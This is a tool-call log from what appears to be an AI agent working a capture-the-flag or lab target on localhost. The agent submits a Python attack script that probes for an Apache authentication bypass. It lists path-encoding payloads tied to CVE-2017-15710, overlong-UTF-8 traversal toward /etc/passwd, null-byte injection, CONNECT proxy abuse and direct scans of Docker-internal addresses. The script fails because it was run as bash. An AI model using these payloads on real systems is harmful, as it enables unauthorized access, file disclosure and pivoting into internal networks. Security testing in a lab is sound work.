# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-7
- **Identifier**: cve_2017_15710_and_proxy_vecto
- **Call ID**: 3IwzlpC8NVlDBv3KnTevTVQQs6g

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    #!/usr/bin/env python3
    import socket, sys

    HOST='127.0.0.1'; PORT=32829

    def req(payload, t=4):
        s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
        s.settimeout(t)
        try:
            s.connect((HOST,PORT))
            s.sendall(payload)
            r=b''
            try:
                while True:
                    c=s.recv(4096)
                    if not c: break
                    r+=c
            except: pass
            s.close()
            return r
        except Exception as e:
            s.close()
            return f'ERROR:{e}'.encode()

    def line(r):
        if not r: return '(empty)'
        return r.split(b'\r\n')[0].decode('utf-8','replace')[:80]

    # V1: CVE-2017-15710 - Apache 2.4.0-2.4.26 path matching bypass
    # The vuln: ap_getparents normalizes differently from filesystem
    # Try: trailing space, %09 (tab), %2e, various encodings that bypass .htaccess match
    print("="*60)
    print("V1: CVE-2017-15710 path encoding bypass vectors")
    print("="*60)
    cve_paths = [
        "/index%20.php",        # trailing space in filename
        "/index.php ",          # space after path (before HTTP/1.1)
        "/index%09.php",        # tab in filename
        "/%2e%2e/flag",         # encoded traversal
        "/./././flag",          # redundant path
        "/flag;param=value",    # semicolon path param
        "/flag%3badmin=1",      # encoded semicolon
        "/%66lag",              # partial encode 'f'
        "/fl%61g",              # partial encode 'a'
        "/%66%6c%61%67",        # full encode 'flag'
        "/index.php/.",         # trailing dot after valid path
        "/index.php/",          # trailing slash
        "/index.php%2F.",       # encoded slash
        "/index.html%00",       # null byte truncation
        "/index.php%00.html",   # null byte injection
    ]
    for p in cve_paths:
        payload = f"GET {p} HTTP/1.1\r\nHost: 127.0.0.1:32829\r\n\r\n".encode()
        r = req(payload, t=3)
        status = line(r)
        # Check if response differs from 401 baseline
        if b'401' not in r[:50] or len(r) > 500:
            print(f"  [DIFF] {p:30s} -> {status} ({len(r)}B)")
        else:
            print(f"  {p:30s} -> {status}")

    # V2: CONNECT method through proxy
    print("\n" + "="*60)
    print("V2: CONNECT method (proxy exploitation)")
    print("="*60)
    connect_targets = [
        "172.18.0.2:80",
        "127.0.0.1:80",
        "127.0.0.1:32829",
        "172.18.0.1:80",
    ]
    for target in connect_targets:
        payload = f"CONNECT {target} HTTP/1.1\r\nHost: {target}\r\n\r\n".encode()
        r = req(payload, t=3)
        status = line(r)
        if b'200' in r[:30]:
            print(f"  [SUCCESS] CONNECT {target} -> {status}")
        else:
            print(f"  CONNECT {target} -> {status}")

    # V3: Malformed request line - null byte
    print("\n" + "="*60)
    print("V3: Malformed request line vectors")
    print("="*60)
    malformed = [
        b"GET / HTTP/1.1\x00\r\nHost: 127.0.0.1:32829\r\n\r\n",
        b"GET /\x00 HTTP/1.1\r\nHost: 127.0.0.1:32829\r\n\r\n",
        b"GET /icons/README/../ HTTP/1.1\r\nHost: 127.0.0.1:32829\r\n\r\n",
        b"GET /icons/..%2f../ HTTP/1.1\r\nHost: 127.0.0.1:32829\r\n\r\n",
        b"GET /icons/../../ HTTP/1.1\r\nHost: 127.0.0.1:32829\r\n\r\n",
        b"GET /icons/..%c0%af..%c0%afetc/passwd HTTP/1.1\r\nHost: 127.0.0.1:32829\r\n\r\n",
        b"GET /icons/%c0%af%c0%af%c0%afetc/passwd HTTP/1.1\r\nHost: 127.0.0.1:32829\r\n\r\n",
        b"GET /icons/%uff0e%uff0e/etc HTTP/1.1\r\nHost: 127.0.0.1:32829\r\n\r\n",
    ]
    for p in malformed:
        r = req(p, t=3)
        status = line(r)
        desc = p.split(b'\r\n')[0][:50].decode('utf-8','replace')
        if b'401' not in r[:50] or len(r) > 500:
            print(f"  [DIFF] {desc:50s} -> {status} ({len(r)}B)")
        else:
            print(f"  {desc:50s} -> {status}")

    # V4: Try to access Docker internal network
    print("\n" + "="*60)
    print("V4: Docker internal IP direct access")
    print("="*60)
    def req_host(host, port, payload, t=2):
        s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
        s.settimeout(t)
        try:
            s.connect((host,port))
            s.sendall(payload)
            r=b''
            try:
                while True:
                    c=s.recv(4096)
                    if not c: break
                    r+=c
            except: pass
            s.close()
            return r
        except Exception as e:
            s.close()
            return str(e).encode()

    for h,p in [('172.18.0.2',80),('172.18.0.1',80),('172.18.0.3',80),('172.18.0.2',32829)]:
        payload = b"GET /icons/README HTTP/1.1\r\nHost: 172.18.0.2\r\n\r\n"
        r = req_host(h, p, payload)
        print(f"  {h}:{p} -> {line(r)[:60]}")

    # V5: Apache specific - try .htaccess with different path matching
    # If .htaccess uses <Files> or <Location>, these might bypass
    print("\n" + "="*60)
    print("V5: Apache path matching bypass via Location vs Files")
    print("="*60)
    # If auth is on "/" but files are served from DocumentRoot,
    # try to trigger different matching paths
    bypass_paths = [
        "/index",          # no extension
        "/index.htm",
        "/index.html",
        "/index.php",
        "/index.php.html",
        "/index.php/..",
        "/index.php%20",
        "/index.php%09",
        "/index.php%23",   # # fragment
        "/index.php%3f",   # ? before query
        "/icons/README/..",
        "/icons/README%20",
        "/icons/README%09",
    ]
    for p in bypass_paths:
        payload = f"GET {p} HTTP/1.1\r\nHost: 127.0.0.1:32829\r\n\r\n".encode()
        r = req(payload, t=3)
        status = line(r)
        size = len(r)
        if b'401' not in r[:50] or size > 500:
            print(f"  [DIFF] {p:25s} -> {status} ({size}B)")
        else:
            print(f"  {p:25s} -> {status}")

    print("\nDONE - all CVE/proxy vectors tested")
shell: ""
timeout: 25
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 25 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_1776731853.sh
[info] Stderr(stream):
/home/djx/yakit-projects/temp/ai_bash_script_1776731853.sh: line 7: import: command not found
/home/djx/yakit-projects/temp/ai_bash_script_1776731853.sh: line 11: syntax error near unexpected token `('
/home/djx/yakit-projects/temp/ai_bash_script_1776731853.sh: line 11: `def req(payload, t=4):'

[error] bash command execution failed (exit code 2): exit status 2
[info] TIP: Bash is executed as a login shell. If PATH/env differs from your terminal, check /etc/profile and your bash profile files.
[info] Execution completed in 0s
``````````

## STDERR

(empty)
